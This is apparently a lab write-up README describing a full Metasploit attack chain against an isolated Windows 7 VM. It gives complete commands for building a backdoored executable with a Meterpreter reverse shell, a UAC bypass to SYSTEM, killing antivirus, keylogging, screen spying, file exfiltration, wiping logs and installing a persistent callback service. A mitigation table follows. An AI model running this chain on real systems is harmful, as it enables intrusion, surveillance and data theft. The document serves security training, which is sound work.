**▶ [Open the live demo](https://sgarbii.github.io/Attack-Simulation-Windows7/)**

# Full Attack Chain on Windows 7 — From Backdoor to Persistence

🌐 **Idioma / Language:** **English** · [Português](README.pt-BR.md)

Hands-on project (DIO). A single Windows 7 victim is compromised end to end: building a **backdoored
executable** with `msfvenom`, delivering it, catching the **Meterpreter** session, **migrating** to a stable
process, **escalating privileges** to `NT AUTHORITY\SYSTEM`, **extracting data & spying**, and finally
installing **persistence** so access survives a reboot — the complete life cycle of a compromise with
**Metasploit** and **Meterpreter**.

> ⚠️ **Legal and ethical notice**
> All tests were performed in an **isolated, personal lab** (host-only network) against a deliberately
> unpatched virtual machine, with no internet access. Attacking third-party systems **without written
> authorization is a crime**. Use this material only for study in a controlled environment.

---

## Table of contents

- [Goal](#goal)
- [Lab environment](#lab-environment)
- [Tools used](#tools-used)
- [Stage 1 — Building & delivering the backdoor (msfvenom)](#stage-1--building--delivering-the-backdoor-msfvenom)
- [Stage 2 — Catching the session & handler automation](#stage-2--catching-the-session--handler-automation)
- [Stage 3 — Recon and process migration](#stage-3--recon-and-process-migration)
- [Stage 4 — Privilege escalation (UAC bypass → SYSTEM)](#stage-4--privilege-escalation-uac-bypass--system)
- [Stage 5 — Data extraction & spying](#stage-5--data-extraction--spying)
- [Stage 6 — Session persistence](#stage-6--session-persistence)
- [Mitigation measures](#mitigation-measures)
- [Takeaways](#takeaways)
- [References](#references)

---

## Goal

- Walk the **full attack life cycle** on one host: generate a payload, get in, stabilize, escalate, extract,
  and keep access.
- See how each Metasploit piece fits in: payload generation (`msfvenom`), a **listener** (`multi/handler`),
  **local exploits** (`bypassuac`, `persistence_service`), native **Meterpreter** features, and
  **resource-script automation**.
- Fix the key distinction: **post-exploitation / local modules act on a `SESSION`, not on `RHOSTS`**.
- Document every action and the corresponding mitigation.

> **Session ids vary per run.** The ids shown below (`1`, `2`, `3`…) come from `sessions -l` at the moment each
> step was executed — always confirm the right id with `sessions -l` before acting on a session.

---

## Lab environment

VMs in **VirtualBox**, on a **Host-Only network**, isolated from the internet.

| VM | Role | IP | Notes |
|---|---|---|---|
| **Kali Linux** | Attacker (`LHOST`) | 192.168.56.102 | Builds/serves the payload; runs Metasploit; receives every callback |
| **Windows 7** | Target / victim | 192.168.56.104 | Standard user runs the `.exe`; UAC enabled; unpatched |

```
Kali Linux (attacker) -- 192.168.56.102
  |
  |-- HTTP (Apache) --------------> delivers Update.exe to the victim
  |-- reverse_tcp callback (4444) <--- Windows 7 -- 192.168.56.104 (victim runs the .exe)
  |-- reverse_tcp callback (2022) <--- elevated / persistence session
```

**Target configuration notes (Windows 7):** User Account Control (UAC) enabled, no security updates installed
— lab purposes only; a clean snapshot was taken beforehand for easy restoring.

---

## Tools used

| Tool | Purpose |
|---|---|
| **msfvenom** | Generates the standalone backdoored `.exe` (Meterpreter reverse shell) |
| **Apache2** | Local web server used to deliver the `.exe` to the victim |
| **Metasploit Framework / msfconsole** | Listener, local exploits and post modules (`-r` runs a resource script) |
| **multi/handler** | Generic listener that catches the reverse connection from the payload |
| **Meterpreter** | Post-exploitation payload (recon, migration, spying, file transfer) |
| **exploit/windows/local/bypassuac** | Bypasses UAC to spawn a higher-integrity session |
| **exploit/windows/local/persistence_service** | Installs a persistent service that reconnects after reboot |

---

## Stage 1 — Building & delivering the backdoor (msfvenom)

**Concept:** `msfvenom` generates a standalone malicious **payload** — here, a Windows `.exe` with an embedded
**Meterpreter reverse shell**. This attack needs no software vulnerability: it relies on **social
engineering**, i.e. getting the victim to download and run the file.

**1. Generate the backdoored executable on Kali**
```bash
msfvenom -p windows/meterpreter/reverse_tcp -a x86 --platform windows -f exe LHOST=192.168.56.102 LPORT=4444 -o Update.exe
```

| Flag | Meaning |
|---|---|
| `-p` | Payload to embed (here, a Windows Meterpreter reverse TCP shell) |
| `-a` | Target architecture (`x86`, `x64`, …) |
| `--platform` | Target platform (`windows`, `linux`, `android`, …) |
| `-f` | Output format (`exe`, `apk`, `elf`, …) |
| `LHOST` / `LPORT` | Attacker's address and port the payload will call back to |
| `-o` | Output file name |

*Useful variation:* `-x <template.exe> -k` embeds the payload into a **real program** used as a decoy, keeping
the original working so the victim notices nothing.

**2. Serve the file to the victim from Kali**
```bash
service apache2 start        # start the local web server
cp Update.exe /var/www/html  # drop the backdoor into Apache's web root
cd /var/www/html
ls                           # confirm the file is being served
```
The victim (Windows 7) then downloads `Update.exe` from `http://192.168.56.102/Update.exe`.

---

## Stage 2 — Catching the session & handler automation

**Concept:** `multi/handler` is the **listener** that catches the callback when the victim runs the file and
opens the Meterpreter session. The payload inside the `.exe` must match the handler's payload/`LHOST`/`LPORT`.

**Walkthrough (manual)**
```bash
msfconsole

use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp   # same payload embedded in the .exe
set LHOST 192.168.56.102                       # Kali (attacker) — where the victim calls back
set LPORT 4444                                 # must match the msfvenom LPORT
exploit -z                                     # start listening; don't auto-interact with the session
```

### Automating the handler with a resource script

Instead of retyping the handler every time, the same commands were saved to a **resource script**
(`meterpreter.rc`) and loaded at startup.

```bash
nano meterpreter.rc        # create/edit the automation file
```
```
# meterpreter.rc
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.56.102
set LPORT 4444
exploit -z
```
```bash
msfconsole -r meterpreter.rc   # launch msfconsole ALREADY running the script (-r = resource file)
sessions                       # list open sessions
sessions 1                     # interact with session id 1
```

**Result:** once the victim runs `Update.exe`, it calls back to Kali and a **Meterpreter session** opens on the
listener.

*Command notes:*
- `exploit -z` → starts the listener but **does not** interact with the session when it opens (parks it in the
  background) — ideal for automation. `exploit -j` runs it as a background **job**; combine as `exploit -z -j`.
- `msfconsole -r <file>` → runs a resource script at startup; the in-console equivalent is `resource <file>`.
- `set ExitOnSession false` in the script keeps the handler listening for **multiple** callbacks.

---

## Stage 3 — Recon and process migration

**Concept:** with a session open, first understand **where** you are and make the session **stable**. A payload
tied to the original `.exe` dies if the user closes it — so migrate into a long-lived process like
`explorer.exe`.

**Walkthrough**
```bash
sysinfo          # system info: OS, architecture, hostname
getuid           # which user the session is running as
getpid           # PID of the process the session currently lives in
ps               # list running processes (find a stable target PID, e.g. explorer.exe)

migrate 1280     # move the session into another process (here, explorer.exe)
getpid           # confirm: current PID is now 1280 (explorer)
```

**Result:** the session now runs **inside `explorer.exe`**, surviving the original payload being closed and
blending into normal activity.

*Command notes:*
- `ps` → `ps -S explorer.exe` filters by name; `ps -U <user>` filters by owner.
- `migrate` → `migrate -N explorer.exe` migrates by **name**; `migrate -P <PID>` by PID.
- Re-run `getuid` after any escalation step to confirm the change.

---

## Stage 4 — Privilege escalation (UAC bypass → SYSTEM)

**Concept:** the initial session is a **standard user**. On a UAC-protected Windows 7, `getsystem` alone fails
(the token stays a filtered standard-user token). The fix is `exploit/windows/local/bypassuac`, which runs
**against an existing session** and spawns a **new high-integrity session** — the prerequisite for `getsystem`
to work.

**Confirm the low privilege first**
```bash
shell            # drop into a native Windows shell (cmd.exe)
whoami           # shows a standard user (e.g. win7\user) — NOT an admin
whoami /priv     # lists the (limited) privileges of the current token
# getsystem here does NOT elevate on UAC-protected Windows 7
exit             # leave the shell, back to Meterpreter
background       # park the session
sessions         # list sessions — note the low-priv session id (1)
```

**Bypass UAC**
```bash
use exploit/windows/local/bypassuac
show options

set payload windows/meterpreter/reverse_tcp
show targets
set target 0                 # target 0 = the default (architecture) option

set LHOST 192.168.56.102     # Kali (attacker)
set LPORT 2022               # a NEW port, different from the first handler (4444)

set SESSION 1                # the existing low-priv session to escalate FROM
show options                 # final review
exploit
background
sessions                     # the new, higher-integrity session appears (id 3)
```

**Escalate to SYSTEM**
```bash
sessions -i 3    # enter the new (elevated) session
getuid           # confirm the user before escalating
getsystem        # impersonate NT AUTHORITY\SYSTEM

shell
whoami           # nt authority\system  <-- full control
whoami /priv     # now shows the full, unfiltered privilege set
```

**Result:** the session runs as **`NT AUTHORITY\SYSTEM`** — complete control of the OS.

*Command notes:*
- A **local** module always needs `set SESSION <id>` — it acts on a session, not on `RHOSTS`.
- `LPORT` must differ from the handler already in use, or the new callback has nowhere to land.
- `getsystem -t 0` tries **all** built-in techniques; `getuid` right after is the proof it worked.

---

## Stage 5 — Data extraction & spying

**Concept:** with full control, the attacker now watches the user, extracts data, and hides the activity. A
`teste.txt` file was created on the Windows 7 machine to act as the "sensitive data".

**Neutralize defenses**
```bash
run post/windows/manage/killav     # terminates known antivirus processes
```
> `run <module>` is shorthand for `use` + `run` in the current session. This is an **old** module (legacy AVs
> only); modern EDR usually resists it — it's here to show the **intent**.

**Spy on the screen**
```bash
run vnc          # injects a VNC server in memory and opens a viewer of the target's screen
screenshare      # streams the target's screen, but in the attacker's BROWSER (screenshare -h for options)
# screenshot     # single still PNG of the desktop, instead of a live stream
```

**Keylogger**
```bash
keyscan_start    # start capturing keystrokes
keyscan_dump     # show what the user has typed so far (can be run repeatedly)
keyscan_stop     # stop the capture
```

**Find and transfer files**
```bash
search -d C:/Users -f *.txt                          # list .txt files under Users (-d dir, -f pattern, -r recurse)

download -h                                          # show download options
download C:/Users/Usuario/Documents/teste.txt        # exfiltrate the file to Kali (-r for a whole folder)

upload -h                                            # show upload options
upload ./teste_upload.txt C:/Users/Usuario/Documents # plant a local file on the target (-r for a folder)
```

**Cover tracks**
```bash
clearev          # clears the Application, System and Security event logs on the target
```

**Result:** AV processes killed, live screen + keystrokes captured, `teste.txt` exfiltrated and a file planted
back, and the event logs wiped.

*Command notes:*
- Meterpreter accepts forward slashes in paths (`C:/Users/...`); backslashes must be escaped (`C:\\Users\\...`).
- `clearev` clears the three main logs at once (no sub-options) — and is itself a loud event (Security Event
  ID `1102`).

---

## Stage 6 — Session persistence

**Concept:** a normal session dies on process exit or reboot. **Persistence** installs something on the victim
that **reconnects automatically**, so access survives a restart without re-exploiting.
`exploit/windows/local/persistence_service` installs a **Windows service** that calls back to the attacker; a
`multi/handler` on Kali catches those reconnections.

**Install the persistent service (from the existing session)**
```bash
use exploit/windows/local/persistence_service
sessions
set SESSION 2                # the session to install persistence FROM
show options
set LHOST 192.168.56.102     # Kali (attacker) — where it will reconnect
set LPORT 2022               # callback port for the persistent service
exploit
```

**Catch the reconnection (listener on Kali)**
```bash
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.56.102
set LPORT 2022               # must match the persistence LPORT
run
```

**Result:** the persistent service was installed and reconnected to the handler — reopening the session
automatically, including after a reboot.

*Command notes:*
- `LHOST` / `LPORT` must be **identical** in the persistence module and in the handler, or the callback never
  lands.
- Persistence **writes to disk** (a service + registry entry) — unlike the in-memory Meterpreter, it leaves
  forensic traces. In the lab, restore the VM **snapshot** afterwards to undo it cleanly.

---

## Mitigation measures

| Stage / action | Mitigation |
|---|---|
| Backdoored `.exe` + delivery | Application whitelisting (AppLocker/WDAC); up-to-date AV/EDR; user awareness; block execution from `Downloads`/`Temp`; inspect/limit outbound HTTP downloads. |
| Catching the session (reverse shell) | Egress filtering / firewall (block unexpected outbound ports like 4444); network monitoring for callback traffic. |
| Process migration / in-memory payload | Behaviour-based EDR (injection into system processes, unusual children of `explorer.exe`); memory scanning. |
| Privilege escalation / UAC bypass | UAC at the highest level ("Always notify"); don't run daily accounts as local admin; **patch the OS**; EDR for token-manipulation. |
| `killav` | Enable **tamper protection**; alert when an AV service stops. |
| Spying (VNC / screenshare / keylogger) | EDR behaviour detection; MFA so captured passwords alone aren't enough; network monitoring for stream traffic. |
| File exfiltration (download) | **DLP**; monitor unusual outbound transfers; encrypt sensitive files at rest. |
| `clearev` (log wiping) | **Forward logs off-host** in real time (SIEM/syslog); alert on log-clear events (Security Event ID 1102). |
| Persistence (service/registry) | **Audit services, scheduled tasks and `Run` keys**; file-integrity monitoring; alert on recurring outbound connections to unusual ports. |

Common thread: **least privilege**, **patching**, **EDR with tamper protection**, **egress filtering** and
**centralized tamper-resistant logging** break this chain at multiple points — because every stage depends on
the victim running untrusted code and on controlling (and hiding from) the local host.

---

## Takeaways

- A real intrusion is a **chain**: build payload → deliver → catch → stabilize (migrate) → escalate →
  extract/spy → hide → persist. Each stage sets up the next.
- **No vulnerability was exploited at the entry point** — the whole thing starts with **social engineering**
  (the victim running `Update.exe`), which is why user awareness matters as much as patching.
- **Local & post modules act on a `SESSION`, not `RHOSTS`** — the key difference from remote exploits.
- **`getsystem` is not magic:** on a UAC-protected host it fails against a filtered token; you first need a
  high-integrity session (`bypassuac`), then it elevates to SYSTEM.
- **Automation matters:** a resource script (`.rc`) turns the repetitive handler setup into one command
  (`msfconsole -r`).
- **In-memory vs on-disk:** Meterpreter's spying runs in memory (hard for disk AV), but **persistence writes to
  disk** and leaves traces — exactly where defenders look. **Covering tracks is loud** too: real-time log
  forwarding turns `clearev` into a detection.

---

## References

- [Metasploit – Documentation](https://docs.metasploit.com/)
- [Meterpreter – Basics (Rapid7)](https://docs.rapid7.com/metasploit/meterpreter-basics/)
- [Metasploit – Resource Scripts](https://docs.metasploit.com/docs/using-metasploit/basics/running-resource-scripts.html)
- [Microsoft – How User Account Control works](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/user-account-control/how-it-works)
- [MITRE ATT&CK – Indicator Removal: Clear Windows Event Logs (T1070.001)](https://attack.mitre.org/techniques/T1070/001/)
- [Kali Linux – Official site](https://www.kali.org/)
